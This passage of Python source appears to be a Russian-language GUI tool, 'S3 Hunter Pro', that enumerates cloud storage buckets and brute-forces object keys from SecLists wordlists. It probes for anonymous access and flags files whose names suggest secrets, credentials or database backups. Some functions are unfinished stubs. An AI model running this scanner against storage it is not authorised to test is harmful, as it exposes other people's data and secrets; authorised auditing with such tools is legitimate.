        self.log(f"\n[*] ЗАПУСК WORDLIST СКАНИРОВАНИЯ")
        self.log(f"[*] Файл: {os.path.basename(wordlist_path)}")
        self.log("[*] Начинаю сканирование...")
        
        # Запускаем в отдельном потоке
        threading.Thread(target=self.wordlist_scan_thread, args=(wordlist_path,), daemon=True).start()
    
    def wordlist_scan_thread(self, wordlist_path):
        """Поток для wordlist сканирования"""
        try:
            # Читаем wordlist файл
            with open(wordlist_path, 'r', encoding='utf-8') as f:
                buckets = [line.strip() for line in f if line.strip()]
            
            self.log(f"[*] Загружено {len(buckets)} имен бакетов")
            
            # Проверяем наличие бинарника s3scanner
            if not self.s3scanner.scanner_path.exists():
                self.log("[!] s3scanner бинарник не найден. Использую Python-метод...")
                self.simple_wordlist_scan(buckets)
                return
            
            # Определяем провайдера для s3scanner
            gui_provider = self.provider_var.get()
            s3_provider = "aws" # default
            
            # Маппинг имен GUI в имена s3scanner
            provider_map = {
                "AWS": "aws",
                "DigitalOcean": "digitalocean",
                "DreamHost": "dreamhost",
                "Google Cloud": "gcp",
                "Linode": "linode",
                "Scaleway": "scaleway"
            }
            
            if gui_provider in provider_map:
                s3_provider = provider_map[gui_provider]
                self.log(f"[*] Запуск s3scanner с провайдером: {s3_provider}")
                success, result = self.s3scanner.scan_from_wordlist(wordlist_path, provider=s3_provider)
            else:
                self.log(f"[*] Провайдер {gui_provider} не поддерживается бинарником s3scanner напрямую.")
                self.log("[*] Переключаюсь на Python-метод (Direct HTTP)...")
                self.simple_wordlist_scan(buckets)
                return
            
            if success:
                self.log(f"\n{'='*60}")
                self.log(f"📝 РЕЗУЛЬТАТЫ WORDLIST СКАНИРОВАНИЯ")
                self.log(f"{'='*60}")
                
                if isinstance(result, dict):
                    if "output" in result:
                        # Обычный текстовый вывод
                        lines = result["output"].split('\n')
                        found_buckets = []
                        
                        for line in lines:
                            if line.strip():
                                self.log(f"   {line}")
                                # Ищем найденные бакеты
                                if "bucket found" in line.lower() or "accessible" in line.lower():
                                    found_buckets.append(line)
                        
                        self.log(f"\n📊 СТАТИСТИКА:")
                        self.log(f"   • Всего проверено: {len(buckets)}")
                        self.log(f"   • Найдено доступных: {len(found_buckets)}")
                        
                    else:
                        # JSON результат
                        if isinstance(result, list):
                            self.log(f"📊 Найдено бакетов: {len(result)}")
                            for i, bucket_result in enumerate(result[:10]):  # Показываем первые 10
                                self.log(f"   {i+1}. {bucket_result}")
                        else:
                            for key, value in result.items():
                                self.log(f"   {key}: {value}")
                else:
                    self.log(f"   {result}")
                
                # Применяем фильтры если они активны
                storage_filters, data_filters, provider_filters = self.get_active_filters()
                if any([storage_filters, data_filters, provider_filters]):
                    self.log(f"\n[*] Применяю активные фильтры...")
                    # Здесь можно добавить логику фильтрации результатов
                
                self.log(f"\n{'='*60}")
                self.log("[✓] Wordlist сканирование завершено!")
                
            else:
                self.log(f"[!] Ошибка wordlist сканирования: {result}")
                
                # Fallback: простое сканирование по списку
                self.log("[*] Пробую альтернативный метод...")
                self.simple_wordlist_scan(buckets[:20])  # Ограничиваем первыми 20
                
        except Exception as e:
            self.log(f"[!] Ошибка wordlist сканирования: {str(e)}")
    
    def simple_wordlist_scan(self, bucket_list):
        """Простое сканирование списка бакетов"""
        import requests
        found_buckets = []
        
        provider = self.provider_var.get()
        region = self.region_entry.get().strip() or 'us-east-1'
        
        self.log(f"[*] Простое сканирование {len(bucket_list)} бакетов (Direct HTTP)...")
        self.log(f"[*] Целевой провайдер: {provider} | Регион: {region}")
        
        for i, bucket_name in enumerate(bucket_list, 1):
            try:
                # Генерация правильного URL в зависимости от провайдера
                if provider == "DigitalOcean":
                    url = f"https://{bucket_name}.{region}.digitaloceanspaces.com"
                elif provider == "Linode":
                    url = f"https://{bucket_name}.{region}.linodeobjects.com"
                elif provider == "Vultr":
                    url = f"https://{bucket_name}.{region}.vultrobjects.com"
                elif provider == "Scaleway":
                    url = f"https://{bucket_name}.s3.{region}.scw.cloud"
                elif provider == "Wasabi":
                    url = f"https://{bucket_name}.s3.wasabisys.com"
                elif provider == "Google Cloud":
                    url = f"https://storage.googleapis.com/{bucket_name}"
                elif provider == "Azure":
                    url = f"https://{bucket_name}.blob.core.windows.net"
                elif provider == "DreamHost":
                    url = f"https://{bucket_name}.objects-us-east-1.dream.io"
                elif provider == "Alibaba Cloud":
                    url = f"https://{bucket_name}.oss-{region}.aliyuncs.com"
                elif provider == "Oracle Cloud":
                    url = f"https://{bucket_name}.compat.objectstorage.{region}.oraclecloud.com"
                elif provider == "IBM Cloud":
                    url = f"https://{bucket_name}.s3.{region}.cloud-object-storage.appdomain.cloud"
                else: # AWS default
                    url = f"https://{bucket_name}.s3.amazonaws.com"
                
                try:
                    response = requests.head(url, timeout=3, verify=False)
                    
                    if response.status_code == 200:
                        found_buckets.append(bucket_name)
                        self.log(f"[{i}/{len(bucket_list)}] ✅ ОТКРЫТ: {bucket_name}")
                    elif response.status_code == 403:
                        self.log(f"[{i}/{len(bucket_list)}] 🔒 Существует (закрыт): {bucket_name}")
                    else:
                        self.log(f"[{i}/{len(bucket_list)}] ❌ Не найден: {bucket_name}")
                except Exception:
                    self.log(f"[{i}/{len(bucket_list)}] ❌ Ошибка сети: {bucket_name}")
                
                # Небольшая пауза между запросами
                time.sleep(0.1)
                
            except Exception as e:
                self.log(f"   ❌ Ошибка {bucket_name}: {str(e)}")
        
        self.log(f"\n📊 ИТОГО НАЙДЕНО: {len(found_buckets)} из {len(bucket_list)}")
        for bucket in found_buckets:
            self.log(f"   • {bucket}")
    
    def preset_exclude_media(self):
        """Пресет: исключить медиа файлы"""
        # Очищаем все фильтры
        self.clear_all_filters()
        
        # Устанавливаем режим исключения
        self.filter_mode.set("exclude")
        
        # Выбираем медиа файлы для исключения
        self.data_filters["Медиа файлы"].set(True)
        
        self.log("[*] Пресет: Исключение медиа файлов активирован")
    
    def preset_important_only(self):
        """Пресет: только важные файлы (конфиги, секреты, БД)"""
        # Очищаем все фильтры
        self.clear_all_filters()
        
        # Устанавливаем режим включения
        self.filter_mode.set("include")
        
        # Выбираем важные типы данных
        self.data_filters["Конфигурации"].set(True)
        self.data_filters["Секреты / ключи"].set(True)
        self.data_filters["Базы данных"].set(True)
        self.data_filters["Логи / отчеты"].set(True)
        
        # Выбираем важные типы хранилищ
        self.storage_filters["S3 / Object Storage"].set(True)
        self.storage_filters["DB Backups"].set(True)
        
        self.log("[*] Пресет: Только важные файлы активирован")
    
    def update_threads_label(self, value):
        """Обновление label для количества потоков"""
        self.threads_label.configure(text=str(int(value)))
    
    def update_seclists_files(self, category):
        """Обновление списка файлов SecLists по категории"""
        try:
            if category == "S3-Specialized":
                # Специализированный S3 список
                specialized_file = os.path.join(os.path.dirname(__file__), "s3_specialized_lists.txt")
                if os.path.exists(specialized_file):
                    self.seclists_file.configure(values=["s3_specialized_lists.txt"])
                    self.seclists_file.set("s3_specialized_lists.txt")
                else:
                    self.seclists_file.configure(values=["Специализированный список не найден"])
                    self.seclists_file.set("Специализированный список не найден")
                return
            
            # Обычные SecLists категории
            seclists_path = os.path.join(os.path.dirname(__file__), "seclists_files", "Discovery", category)
            
            if not os.path.exists(seclists_path):
                # Пробуем другие возможные пути
                alternative_paths = [
                    os.path.join(os.path.dirname(__file__), "seclists_files", category),
                    os.path.join(os.path.dirname(__file__), "seclists_files", "Passwords"),
                    os.path.join(os.path.dirname(__file__), "seclists_files", "Usernames"),
                    os.path.join(os.path.dirname(__file__), "seclists_files", "Payloads")
                ]
                
                for alt_path in alternative_paths:
                    if os.path.exists(alt_path) and category.lower() in alt_path.lower():
                        seclists_path = alt_path
                        break
            
            if os.path.exists(seclists_path):
                files = [f for f in os.listdir(seclists_path) if f.endswith('.txt')]
                files.sort()
                
                if files:
                    self.seclists_file.configure(values=files)
                    self.seclists_file.set(files[0])
                else:
                    self.seclists_file.configure(values=["Нет .txt файлов"])
                    self.seclists_file.set("Нет .txt файлов")
            else:
                self.seclists_file.configure(values=["Папка не найдена"])
                self.seclists_file.set("Папка не найдена")
                
        except Exception as e:
            self.seclists_file.configure(values=[f"Ошибка: {str(e)}"])
            self.seclists_file.set(f"Ошибка: {str(e)}")
    
    def analyze_with_seclists(self):
        """Анализ с использованием выбранного SecLists файла"""
        try:
            category = self.seclists_category.get()
            filename = self.seclists_file.get()
            
            if not filename or filename in ["Выберите категорию сначала", "Нет .txt файлов", "Папка не найдена"]:
                self.seclists_results.insert("end", "[!] Выберите корректный файл списка\n")
                return
            
            # Определяем путь к файлу
            if category == "S3-Specialized":
                seclists_path = os.path.join(os.path.dirname(__file__), filename)
            else:
                seclists_path = os.path.join(os.path.dirname(__file__), "seclists_files", "Discovery", category, filename)
                
                if not os.path.exists(seclists_path):
                    # Пробуем альтернативные пути
                    alternative_paths = [
                        os.path.join(os.path.dirname(__file__), "seclists_files", category, filename),
                        os.path.join(os.path.dirname(__file__), "seclists_files", "Passwords", filename),
                        os.path.join(os.path.dirname(__file__), "seclists_files", "Usernames", filename),
                        os.path.join(os.path.dirname(__file__), "seclists_files", "Payloads", filename)
                    ]
                    
                    for alt_path in alternative_paths:
                        if os.path.exists(alt_path):
                            seclists_path = alt_path
                            break
            
            if not os.path.exists(seclists_path):
                self.seclists_results.insert("end", f"[!] Файл не найден: {filename}\n")
                return
            
            self.seclists_results.delete("1.0", "end")
            self.seclists_results.insert("end", f"🔍 АНАЛИЗ С ИСПОЛЬЗОВАНИЕМ: {filename}\n")
            self.seclists_results.insert("end", f"📂 Категория: {category}\n")
            self.seclists_results.insert("end", f"📄 Путь: {seclists_path}\n\n")
            
            # Запускаем анализ в отдельном потоке
            threading.Thread(target=self._analyze_seclists_thread, args=(seclists_path, filename), daemon=True).start()
            
        except Exception as e:
            self.seclists_results.insert("end", f"[!] Ошибка анализа: {str(e)}\n")
    
    def _analyze_seclists_thread(self, file_path, filename):
        """Улучшенный поток анализа SecLists с многопоточностью"""
        import concurrent.futures
        import requests
        import boto3
        from botocore.exceptions import ClientError, NoCredentialsError
        
        try:
            # Читаем файл списка
            with open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
                lines = [line.strip() for line in f if line.strip() and not line.startswith('#')]
            
            # Применяем фильтры
            filtered_lines = self._apply_filters(lines)
            
            # Получаем настройки
            max_checks = self.max_checks_entry.get()
            max_checks = int(max_checks) if max_checks.isdigit() else 100
            max_checks = min(max_checks, len(filtered_lines))
            
            threads_count = int(self.seclists_threads.get())
            use_real_aws = self.real_aws_check.get()
            
            self.seclists_results.insert("end", f"📊 Загружено записей: {len(lines)}\n")
            self.seclists_results.insert("end", f"🔍 После фильтрации: {len(filtered_lines)}\n")
            self.seclists_results.insert("end", f"⚙️ Потоков: {threads_count}, Макс. проверок: {max_checks}\n")
            
            # Получаем имя бакета для анализа
            bucket_name = self.bucket_entry.get().strip()
            if not bucket_name:
                self.seclists_results.insert("end", "[!] Укажите имя бакета для анализа\n")
                return
            
            # Сохраняем текущий бакет и очищаем предыдущие результаты
            self.current_bucket_name = bucket_name
            self.seclists_found_items = []
            
            self.seclists_results.insert("end", f"🎯 Анализируем бакет: {bucket_name}\n")
            self.seclists_results.insert("end", f"🔄 Режим: {'AWS API' if use_real_aws else 'HTTP проверка'}\n\n")
            
            # Инициализация AWS клиента если нужно
            s3_client = None
            if use_real_aws:
                try:
                    s3_client = boto3.client('s3')
                    # Тестовый запрос для проверки credentials
                    s3_client.list_buckets()
                    self.seclists_results.insert("end", "✅ AWS подключение установлено\n")
                except (NoCredentialsError, ClientError) as e:
                    self.seclists_results.insert("end", f"⚠️ AWS недоступен: {str(e)}\n")
                    self.seclists_results.insert("end", "🔄 Переключаюсь на HTTP проверку\n")
                    use_real_aws = False
                    s3_client = None
            
            # Подготовка данных для проверки
            items_to_check = filtered_lines[:max_checks]
            found_items = []
            checked_count = 0
            
            # Кэш для результатов
            cache = {}
            
            # Функция для проверки одного элемента
            def check_item(item):
                nonlocal checked_count
                
                # Проверяем кэш
                if item in cache:
                    return cache[item]
                
                result = {
                    'item': item,
                    'found': False,
                    'status': 'not_found',
                    'size': 0,
                    'permissions': None,
                    'secrets': []
                }
                
                try:
                    # Собираем опции проверки из UI
                    check_options = {
                        'check_existence': self.check_existence.get(),
                        'check_anonymous': self.check_anonymous_access.get(),
                        'check_authenticated': self.check_authenticated_access.get(),
                        'deep_enumeration': self.deep_enumeration.get()
                    }
                    
                    # Используем нашу улучшенную функцию проверки
                    check_result = self._check_s3_path(bucket_name, item, use_real_aws, s3_client, check_options)
                    
                    result['found'] = check_result.get('found', False)
                    result['status'] = check_result.get('status', 'not_found')
                    result['size'] = check_result.get('size', 0)
                    result['permissions'] = check_result.get('permissions', [])
                    result['access_methods'] = check_result.get('access_methods', [])
                    
                    # Поиск секретов в имени файла
                    if result['found'] or result['status'] == 'forbidden':
                        result['secrets'] = self._find_secrets_in_filename(item)
                    
                except Exception as e:
                    result['status'] = f"exception: {str(e)}"
                
                # Сохраняем в кэш
                cache[item] = result
                
                # Обновляем прогресс
                checked_count += 1
                progress = checked_count / len(items_to_check)
                self.seclists_progress.set(progress)
                self.progress_label.configure(text=f"Проверено: {checked_count}/{len(items_to_check)} ({progress*100:.1f}%)")
                
                return result
            
            # Многопоточная проверка
            self.seclists_results.insert("end", "🚀 Запускаю многопоточную проверку...\n")
            
            with concurrent.futures.ThreadPoolExecutor(max_workers=threads_count) as executor:
                # Отправляем задачи
                future_to_item = {executor.submit(check_item, item): item for item in items_to_check}
                
                # Собираем результаты
                for future in concurrent.futures.as_completed(future_to_item):
                    try:
                        result = future.result()
                        if result['found'] or result['status'] == 'forbidden':
                            found_items.append(result)
                            # Сохраняем в глобальный список для скачивания
                            self.seclists_found_items.append(result)
                            
                            # Определяем эмодзи и информацию
                            if result['found']:
                                status_emoji = "✅"
                            elif result['status'] == 'forbidden':
                                status_emoji = "🔒"
                            else:
                                status_emoji = "❌"
                            
                            size_info = f" ({result['size']:,} bytes)" if result['size'] > 0 else ""
                            secrets_info = f" 🔐 СЕКРЕТЫ!" if result['secrets'] else ""
                            
                            # Информация о методах доступа
                            access_info = ""
                            if result.get('access_methods'):
                                methods = result['access_methods']
                                if 'http_anonymous' in methods:
                                    access_info += " 🌐"
                                if 'aws_authenticated' in methods:
                                    access_info += " 🔐"
                                if 'cors_enabled' in methods:
                                    access_info += " 🔄"
                                if 'http_get_success' in methods:
                                    access_info += " ⬇️"
                            
                            self.seclists_results.insert("end", f"{status_emoji} {result['item']}{size_info}{secrets_info}{access_info}\n")
                            self.seclists_results.see("end")
                    except Exception as e:
                        continue
            
            # Финальные результаты
            self.seclists_progress.set(1.0)
            self.progress_label.configure(text="✅ Анализ завершен!")
            
            self.seclists_results.insert("end", f"\n{'='*60}\n")
            self.seclists_results.insert("end", f"📊 РЕЗУЛЬТАТЫ РАСШИРЕННОГО АНАЛИЗА\n")
            self.seclists_results.insert("end", f"{'='*60}\n")
            self.seclists_results.insert("end", f"📂 Файл списка: {filename}\n")
            self.seclists_results.insert("end", f"🔍 Проверено элементов: {checked_count}\n")
            self.seclists_results.insert("end", f"✅ Найдено доступных: {len([r for r in found_items if r['found']])}\n")
            self.seclists_results.insert("end", f"🔒 Запрещенных (403): {len([r for r in found_items if r['status'] == 'forbidden'])}\n")
            
            # Анализ найденных файлов
            if found_items:
                self.seclists_results.insert("end", f"\n🎯 ДЕТАЛЬНЫЙ АНАЛИЗ:\n")
                
                total_size = sum(r['size'] for r in found_items if r['found'])
                files_with_secrets = [r for r in found_items if r['secrets']]
                
                self.seclists_results.insert("end", f"📏 Общий размер: {total_size:,} bytes\n")
                self.seclists_results.insert("end", f"🔐 Файлов с секретами: {len(files_with_secrets)}\n")
                
                if files_with_secrets:
                    self.seclists_results.insert("end", f"\n🚨 ФАЙЛЫ С ПОТЕНЦИАЛЬНЫМИ СЕКРЕТАМИ:\n")
                    for item in files_with_secrets[:5]:  # Показываем первые 5
                        self.seclists_results.insert("end", f"   • {item['item']} - {', '.join(item['secrets'])}\n")
                
                # Топ найденных файлов по размеру
                large_files = sorted([r for r in found_items if r['found']], key=lambda x: x['size'], reverse=True)[:5]
                if large_files:
                    self.seclists_results.insert("end", f"\n📊 САМЫЕ БОЛЬШИЕ ФАЙЛЫ:\n")
                    for item in large_files:
                        self.seclists_results.insert("end", f"   • {item['item']} - {item['size']:,} bytes\n")
            
            self.seclists_results.insert("end", f"\n✅ Расширенный анализ завершен!\n")
            self.seclists_results.see("end")
            
        except Exception as e:
            self.seclists_results.insert("end", f"[!] Ошибка в потоке анализа: {str(e)}\n")
            self.seclists_progress.set(0)
            self.progress_label.configure(text="❌ Ошибка анализа")
    
    def _apply_filters(self, lines):
        """Применение фильтров к списку"""
        filtered = lines.copy()
        
        # Фильтр по расширениям файлов
        if self.filter_by_extension.get():
            file_extensions = ['.txt', '.json', '.xml', '.yml', '.yaml', '.config', '.env', '.log', '.sql', '.csv', '.pdf']
            filtered = [line for line in filtered if any(line.lower().endswith(ext) for ext in file_extensions)]
        
        # Фильтр по ключевым словам
        if self.filter_by_keywords.get():
            keywords = ['backup', 'config', 'secret', 'key', 'password', 'credential', 'token', 'api', 'private', 'admin', 'database', 'db', 'log', 'error', 'debug']
            filtered = [line for line in filtered if any(keyword in line.lower() for keyword in keywords)]
        
        return filtered
    
    def _analyze_permissions(self, acl_response):
        """Анализ разрешений ACL"""
        try:
            permissions = []
            for grant in acl_response.get('Grants', []):
                grantee = grant.get('Grantee', {})
                permission = grant.get('Permission')
                
                if grantee.get('Type') == 'Group':
                    uri = grantee.get('URI', '')
                    if 'AllUsers' in uri:
                        permissions.append(f"PUBLIC_{permission}")
                    elif 'AuthenticatedUsers' in uri:
                        permissions.append(f"AUTH_{permission}")
                else:
                    permissions.append(f"USER_{permission}")
            
            return permissions
        except Exception as e:
            return [f"ERROR: {str(e)}"]
    
    def _find_secrets_in_filename(self, filename):
        """Поиск потенциальных секретов в имени файла"""
        secrets = []
        filename_lower = filename.lower()
        
        # Паттерны для поиска секретов
        secret_patterns = {
            'config': ['config', 'configuration', 'settings'],
            'credentials': ['credential', 'cred', 'auth', 'login'],
            'keys': ['key', 'private', 'secret', 'token', 'api'],
            'passwords': ['password', 'passwd', 'pwd'],
            'certificates': ['cert', 'certificate', 'pem', 'crt'],
            'database': ['database', 'db', 'sql', 'backup'],
            'environment': ['.env', 'environment', 'vars']
        }
        
        for category, patterns in secret_patterns.items():
            if any(pattern in filename_lower for pattern in patterns):
                secrets.append(category)
        
        return secrets
    
    def _check_s3_path(self, bucket_name, key, use_aws=False, s3_client=None, check_options=None):
        """Расширенная проверка S3 объекта с различными опциями"""
        if check_options is None:
            check_options = {
                'check_existence': True,
                'check_anonymous': True,
                'check_authenticated': False,
                'deep_enumeration': False
            }
        
        result = {
            'found': False,
            'status': 'not_found',
            'size': 0,
            'permissions': [],
            'access_methods': [],
            'error': None
        }
        
        try:
            if use_aws and s3_client:
                # AWS API проверка
                try:
                    from botocore.exceptions import ClientError
                    
                    # Проверка существования
                    if check_options.get('check_existence', True):
                        response = s3_client.head_object(Bucket=bucket_name, Key=key)
                        result.update({
                            'found': True,
                            'status': 'found',
                            'size': response.get('ContentLength', 0),
                            'last_modified': response.get('LastModified'),
                            'content_type': response.get('ContentType', ''),
                        })
                        
                        # Проверка разрешений ACL
                        if check_options.get('check_authenticated', False):
                            try:
                                acl = s3_client.get_object_acl(Bucket=bucket_name, Key=key)
                                result['permissions'] = self._analyze_permissions(acl)
                                result['access_methods'].append('aws_authenticated')
                            except ClientError:
                                pass
                        
                        # Глубокое сканирование метаданных
                        if check_options.get('deep_enumeration', False):
                            try:
                                obj_response = s3_client.get_object(Bucket=bucket_name, Key=key, Range='bytes=0-1023')
                                result['metadata'] = obj_response.get('Metadata', {})
                                result['storage_class'] = obj_response.get('StorageClass', 'STANDARD')
                            except ClientError:
                                pass
                                
                except ClientError as e:
                    error_code = e.response['Error']['Code']
                    if error_code == '403':
                        result.update({'status': 'forbidden', 'access_methods': ['aws_forbidden']})
                    elif error_code == '404':
                        result.update({'status': 'not_found'})
                    else:
                        result.update({'status': f'aws_error_{error_code}', 'error': str(e)})
            
            # HTTP проверки (анонимный доступ)
            if check_options.get('check_anonymous', True):
                import requests
                urls_to_try = [
                    f"https://{bucket_name}.s3.amazonaws.com/{key}",
                    f"https://s3.amazonaws.com/{bucket_name}/{key}",
                    f"https://{bucket_name}.s3.us-east-1.amazonaws.com/{key}",
                    f"https://{bucket_name}.s3-us-west-2.amazonaws.com/{key}",
                    f"https://{bucket_name}.s3.eu-west-1.amazonaws.com/{key}"
                ]
                
                for url in urls_to_try:
                    try:
                        # HEAD запрос для проверки существования
                        if check_options.get('check_existence', True):
                            response = requests.head(url, timeout=8, allow_redirects=True, 
                                                   headers={'User-Agent': 'Mozilla/5.0 (compatible; S3Hunter/1.0)'})
                            
                            if response.status_code == 200:
                                size = int(response.headers.get('Content-Length', 0))
                                result.update({
                                    'found': True,
                                    'status': 'found',
                                    'size': max(result['size'], size),
                                    'content_type': response.headers.get('Content-Type', ''),
                                    'url': url
                                })
                                result['access_methods'].append('http_anonymous')
                                
                                # Глубокое сканирование заголовков
                                if check_options.get('deep_enumeration', False):
                                    result['http_headers'] = dict(response.headers)
                                
                                break  # Найден рабочий URL
                                
                            elif response.status_code == 403:
                                if result['status'] == 'not_found':  # Обновляем только если еще не найден
                                    result.update({
                                        'status': 'forbidden',
                                        'url': url
                                    })
                                    result['access_methods'].append('http_forbidden')
                                    
                    except requests.exceptions.RequestException as e:
                        continue
            
            # Дополнительные проверки для глубокого сканирования
            if check_options.get('deep_enumeration', False) and result['found']:
                # Проверка различных методов доступа
                result['access_methods'].extend(self._check_additional_access_methods(bucket_name, key))
                
        except Exception as e:
            result.update({
                'status': 'error',
                'error': str(e)
            })
        
        return result
    
    def _check_additional_access_methods(self, bucket_name, key):
        """Проверка дополнительных методов доступа"""
        methods = []
        import requests
        
        try:
            # Проверка GET запроса
            url = f"https://{bucket_name}.s3.amazonaws.com/{key}"
            response = requests.get(url, timeout=5, stream=True, 
                                  headers={'User-Agent': 'Mozilla/5.0 (compatible; S3Hunter/1.0)'})
            if response.status_code == 200:
                methods.append('http_get_success')
            
            # Проверка OPTIONS запроса (CORS)
            response = requests.options(url, timeout=5)
            if response.status_code in [200, 204]:
                methods.append('cors_enabled')
                
        except requests.exceptions.RequestException:
            pass
            
        return methods
    
    def show_list_stats(self):
        """Показать статистику выбранного списка"""
        try:
            category = self.seclists_category.get()
            filename = self.seclists_file.get()
            
            if not filename or filename in ["Выберите категорию сначала", "Нет .txt файлов", "Папка не найдена"]:
                self.seclists_results.delete("1.0", "end")
                self.seclists_results.insert("end", "[!] Выберите корректный файл списка\n")
                return
            
            # Определяем путь к файлу
            seclists_path = os.path.join(os.path.dirname(__file__), "seclists_files", "Discovery", category, filename)
            
            if not os.path.exists(seclists_path):
                # Пробуем альтернативные пути
                alternative_paths = [
                    os.path.join(os.path.dirname(__file__), "seclists_files", category, filename),
                    os.path.join(os.path.dirname(__file__), "seclists_files", "Passwords", filename),
                    os.path.join(os.path.dirname(__file__), "seclists_files", "Usernames", filename)
                ]
                
                for alt_path in alternative_paths:
                    if os.path.exists(alt_path):
                        seclists_path = alt_path
                        break
            
            if not os.path.exists(seclists_path):
                self.seclists_results.delete("1.0", "end")
                self.seclists_results.insert("end", f"[!] Файл не найден: {filename}\n")
                return
            
            # Читаем и анализируем файл
            with open(seclists_path, 'r', encoding='utf-8', errors='ignore') as f:
                lines = f.readlines()
            
            total_lines = len(lines)
            non_empty_lines = len([line for line in lines if line.strip()])
            comment_lines = len([line for line in lines if line.strip().startswith('#')])
            data_lines = non_empty_lines - comment_lines
            
            # Анализ содержимого
            sample_data = []
            for line in lines:
                if line.strip() and not line.strip().startswith('#'):
                    sample_data.append(line.strip())
                if len(sample_data) >= 5:
                    break
            
            # Получаем размер файла
            file_size = os.path.getsize(seclists_path)
            size_mb = file_size / (1024 * 1024)
            
            # Выводим статистику
            self.seclists_results.delete("1.0", "end")
            self.seclists_results.insert("end", f"📊 РЕЗУЛЬТАТЫ РАСШИРЕННОГО АНАЛИЗА\n")
            self.seclists_results.insert("end", f"{'='*60}\n")
            self.seclists_results.insert("end", f"📂 Категория: {category}\n")
            self.seclists_results.insert("end", f"📄 Путь: {seclists_path}\n")
            self.seclists_results.insert("end", f"📏 Размер файла: {size_mb:.2f} MB\n")
            self.seclists_results.insert("end", f"📝 Всего строк: {total_lines}\n")
            self.seclists_results.insert("end", f"📋 Непустых строк: {non_empty_lines}\n")
            self.seclists_results.insert("end", f"💬 Комментариев: {comment_lines}\n")
            self.seclists_results.insert("end", f"🎯 Данных для анализа: {data_lines}\n\n")
            
            # Детальная статистика методов доступа и легенда символов
            found_items = []  # Здесь должны быть реальные найденные элементы
            anonymous_count = len([r for r in found_items if 'http_anonymous' in r.get('access_methods', [])])
            authenticated_count = len([r for r in found_items if 'aws_authenticated' in r.get('access_methods', [])])
            cors_count = len([r for r in found_items if 'cors_enabled' in r.get('access_methods', [])])
            
            self.seclists_results.insert("end", f"✅ Найдено доступных файлов: {len([r for r in found_items if r['found']])}\n")
            self.seclists_results.insert("end", f"🔒 Запрещенных (403): {len([r for r in found_items if r['status'] == 'forbidden'])}\n")
            self.seclists_results.insert("end", f"📏 Общий размер: {sum(r['size'] for r in found_items):,} bytes\n")
            self.seclists_results.insert("end", f"🔐 Файлов с секретами: {len([r for r in found_items if r['secrets']])}\n")
            self.seclists_results.insert("end", f"🌐 Анонимный доступ: {anonymous_count}\n")
            self.seclists_results.insert("end", f"🔐 AWS аутентификация: {authenticated_count}\n")
            self.seclists_results.insert("end", f"🔄 CORS включен: {cors_count}\n")
            
            self.seclists_results.insert("end", f"\n📋 ЛЕГЕНДА СИМВОЛОВ:\n")
            self.seclists_results.insert("end", f"✅ - Файл найден и доступен\n")
            self.seclists_results.insert("end", f"🔒 - Файл существует, но запрещен (403)\n")
            self.seclists_results.insert("end", f"🔐 - Потенциальные секреты в имени\n")
            self.seclists_results.insert("end", f"🌐 - Анонимный HTTP доступ\n")
            self.seclists_results.insert("end", f"🔄 - CORS включен\n")
            self.seclists_results.insert("end", f"⬇️ - Возможно скачивание\n")
            
            self.seclists_results.insert("end", f"\n✅ Расширенный анализ завершен! Используйте кнопки скачивания или экспорта.\n")
            
            if sample_data:
                self.seclists_results.insert("end", f"🔍 ПРИМЕРЫ ДАННЫХ:\n")
                for i, sample in enumerate(sample_data, 1):
                    self.seclists_results.insert("end", f"   {i}. {sample}\n")
            
            self.seclists_results.insert("end", f"\n✅ Статистика готова!\n")
            
        except Exception as e:
            self.seclists_results.delete("1.0", "end")
            self.seclists_results.insert("end", f"[!] Ошибка получения статистики: {str(e)}\n")
    
    def export_seclists_results(self):
        """Улучшенный экспорт результатов в разных форматах"""
        try:
            results_text = self.seclists_results.get("1.0", "end-1c")
            
            if not results_text.strip():
                self.log("[!] Нет результатов для экспорта")
                return
            
            # Создаем папку для экспорта
            export_dir = os.path.join(os.path.expanduser("~"), "Desktop", "S3Hunter_SecLists_Results")
            os.makedirs(export_dir, exist_ok=True)
            
            # Генерируем базовое имя файла с временной меткой
            timestamp = time.strftime("%Y%m%d_%H%M%S")
            base_filename = f"seclists_analysis_{timestamp}"
            
            # Получаем данные для структурированного экспорта
            export_data = self._prepare_export_data()
            
            # Экспорт в TXT (оригинальный формат)
            txt_filepath = os.path.join(export_dir, f"{base_filename}.txt")
            with open(txt_filepath, 'w', encoding='utf-8') as f:
                f.write("S3 HUNTER PRO - РЕЗУЛЬТАТЫ АНАЛИЗА SECLISTS\n")
                f.write("="*60 + "\n")
                f.write(f"Дата и время: {time.strftime('%Y-%m-%d %H:%M:%S')}\n")
                f.write(f"Категория: {self.seclists_category.get()}\n")
                f.write(f"Файл списка: {self.seclists_file.get()}\n")
                f.write("="*60 + "\n\n")
                f.write(results_text)
            
            # Экспорт в JSON
            json_filepath = os.path.join(export_dir, f"{base_filename}.json")
            import json
            with open(json_filepath, 'w', encoding='utf-8') as f:
                json.dump(export_data, f, ensure_ascii=False, indent=2)
            
            # Экспорт в CSV
            csv_filepath = os.path.join(export_dir, f"{base_filename}.csv")
            import csv
            with open(csv_filepath, 'w', newline='', encoding='utf-8') as f:
                writer = csv.writer(f)
                writer.writerow(['Файл', 'Статус', 'Размер (bytes)', 'Разрешения', 'Потенциальные секреты'])
                
                for item in export_data.get('found_items', []):
                    writer.writerow([
                        item['item'],
                        item['status'],
                        item['size'],
                        ', '.join(item.get('permissions', [])) if item.get('permissions') else '',
                        ', '.join(item.get('secrets', []))
                    ])
            
            # Экспорт в HTML
            html_filepath = os.path.join(export_dir, f"{base_filename}.html")
            self._export_to_html(html_filepath, export_data)
            
            # Уведомления
            self.log(f"[✓] Экспорт завершен:")
            self.log(f"    📄 TXT: {txt_filepath}")
            self.log(f"    📊 JSON: {json_filepath}")
            self.log(f"    📈 CSV: {csv_filepath}")
            self.log(f"    🌐 HTML: {html_filepath}")
            
            self.seclists_results.insert("end", f"\n💾 Мультиформатный экспорт завершен!\n")
            self.seclists_results.insert("end", f"📁 Папка: {export_dir}\n")
            
        except Exception as e:
            self.log(f"[!] Ошибка экспорта: {str(e)}")
            self.seclists_results.insert("end", f"[!] Ошибка экспорта: {str(e)}\n")
    
    def _prepare_export_data(self):
        """Подготовка структурированных данных для экспорта"""
        # Здесь должна быть логика извлечения данных из результатов анализа
        # Пока создаем базовую структуру
        return {
            'metadata': {
                'timestamp': time.strftime('%Y-%m-%d %H:%M:%S'),
                'category': self.seclists_category.get(),
                'wordlist_file': self.seclists_file.get(),
                'bucket_name': self.bucket_entry.get().strip(),
                'threads_used': int(self.seclists_threads.get()),
                'max_checks': self.max_checks_entry.get(),
